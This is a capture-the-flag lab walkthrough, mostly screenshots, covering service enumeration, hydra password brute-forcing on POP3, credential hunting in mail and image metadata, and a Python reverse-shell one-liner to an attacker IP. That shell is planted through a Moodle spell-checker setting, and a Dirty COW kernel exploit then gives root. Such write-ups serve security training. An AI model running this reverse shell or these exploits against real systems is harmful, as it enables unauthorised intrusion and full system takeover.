
Performed portscan using rustscan for a faster scan

<img width="723" height="344" alt="image" src="https://github.com/user-attachments/assets/ecac9b8d-62a3-467d-8759-2a82dd9cb148" />


RUnning default scripts using nmap on the open ports 

<img width="1015" height="562" alt="image" src="https://github.com/user-attachments/assets/09da82b5-bebb-4381-8e04-85cac7a311f1" />

Enumeration on port 80 :

<img width="836" height="411" alt="image" src="https://github.com/user-attachments/assets/cfa738c1-8062-4ecc-9d8a-26b0abfb8a4d" />


Says to login on an endpoint ,before that let's inspect source 


<img width="1010" height="282" alt="image" src="https://github.com/user-attachments/assets/7bb3838a-3534-4eaf-8e39-9712a2949ee9" />


It revealed the username and password for the login . So let's login

The passworf is given on ASCII ,so let's decrypt it first

<img width="1151" height="478" alt="image" src="https://github.com/user-attachments/assets/ee7a5a09-e70c-445b-b06e-9924bb760693" />


Let's login 

<img width="1436" height="808" alt="image" src="https://github.com/user-attachments/assets/89483ad5-cf22-4d6e-8637-bab780647b6c" />

The challenge next suggests us to Login on another protocol 

There is no auth available on the SMTP 
So we try to login on the pop3 on port 55007
Looks, like it has another password 
CHallenge suggests to bruteforce using hydra

<img width="1431" height="301" alt="image" src="https://github.com/user-attachments/assets/9eaff138-192d-413a-b548-3a92077eaeaa" />

Let's login and read the messages

<img width="676" height="298" alt="image" src="https://github.com/user-attachments/assets/91b8e34e-833e-4ec4-8773-4e46a865e162" />

USER <username> 
PASS <password>
LIST -> ro list the list of emails
RETR <number>

By this we can read the mails of boris

<img width="683" height="254" alt="image" src="https://github.com/user-attachments/assets/4d14b1d5-6930-4668-9896-cb67e3a10f01" />

The challenge suggests cracking password od other users 
By inspeacting source of the webpage 
The qualified operators are 

Boris and Natalya

So , I attempt to crack Natalya's password

<img width="1440" height="259" alt="image" src="https://github.com/user-attachments/assets/65f8c8b1-ff8c-4676-9f4b-eb00381518f5" />

Once cracked, I read her email ,it said about the secret portal and also gave the credentials to access it

<img width="1440" height="900" alt="image" src="https://github.com/user-attachments/assets/6c5edc08-a5d0-4bd3-b2d8-580427252f9c" />

I logged in using the given credentials

<img width="1440" height="900" alt="image" src="https://github.com/user-attachments/assets/d5602fd0-2933-4b8f-a3a6-cb119fe12e5b" />

There was a calendar file and text file 
The calendar file had no special meta data ,but the text file had said to look for directory image 

<img width="1207" height="511" alt="image" src="https://github.com/user-attachments/assets/f2435104-096c-41b1-bc52-694bfd41e4a1" />

<img width="1440" height="900" alt="image" src="https://github.com/user-attachments/assets/5bbf8709-7ce0-4d99-8a99-371aaab1d60c" />

<img width="1077" height="212" alt="image" src="https://github.com/user-attachments/assets/d6a735ec-56c2-4ec6-ad23-34f9aa50a425" />

found the admin password on the secret directory ,by extracting the meta data 

<img width="562" height="762" alt="image" src="https://github.com/user-attachments/assets/2169d4fc-0f2f-43f5-842f-2047f96b80a2" />

The challenge told us to check on the aspell plugin 

<img width="1420" height="386" alt="image" src="https://github.com/user-attachments/assets/3dd64edb-a903-4d70-bfa5-f4644682df11" />

We inserted a revshell command there

Once done 

You need to move to site administration -> text editor 

You will see our new plugin there 

You need to change it to 

<img width="1363" height="353" alt="image" src="https://github.com/user-attachments/assets/ebe39409-7c23-4a2e-a6a1-8cb8ce6a6747" />


Once done lets create a blog ,where you will find the aspell plugin

<img width="1405" height="509" alt="image" src="https://github.com/user-attachments/assets/3b554738-04ea-4fe1-abe3-6de90e81c062" />


python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("192.168.168.187",1234));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'


<img width="1301" height="432" alt="image" src="https://github.com/user-attachments/assets/00fa5054-f898-4727-9827-60b7a16a68fa" />

This will make the page buffer but we will get the shell on our terminal 

<img width="589" height="184" alt="image" src="https://github.com/user-attachments/assets/b582f2c4-75d5-4702-a5ff-68952f6bd178" />

We sent linuxprivchecker.py on using python server

<img width="1440" height="900" alt="image" src="https://github.com/user-attachments/assets/5e2b6a82-1cae-4a57-815e-4b84895b0424" />


The kernel version is vulnerble to dirty cow exploit

Lets download it from exploit db and share it to the target and execute it 

<img width="1440" height="900" alt="image" src="https://github.com/user-attachments/assets/6018f52d-b874-460d-bf7f-5e0735fd034c" />

There are errors coming while compliling using gcc 

so we used cc ,for that change the gcc here too cc like me 
<img width="1078" height="361" alt="image" src="https://github.com/user-attachments/assets/0df9d68d-84f2-4956-a375-53d26f201ed8" />


<img width="1207" height="724" alt="image" src="https://github.com/user-attachments/assets/b4ed559c-88ce-4aa9-b56a-81fa036cff89" />


Once compiled execute it 

cc exp.c -o exploit
./exploit

Now you will get the root shell

<img width="632" height="395" alt="image" src="https://github.com/user-attachments/assets/c794b019-7745-438a-abe4-01d1a52f5885" />

We explored flag.txt 

But still it asks us to go somewhere on the webpage

<img width="1440" height="900" alt="image" src="https://github.com/user-attachments/assets/169734df-0562-43e3-b97b-8382ecdefab6" />

We completed the room !
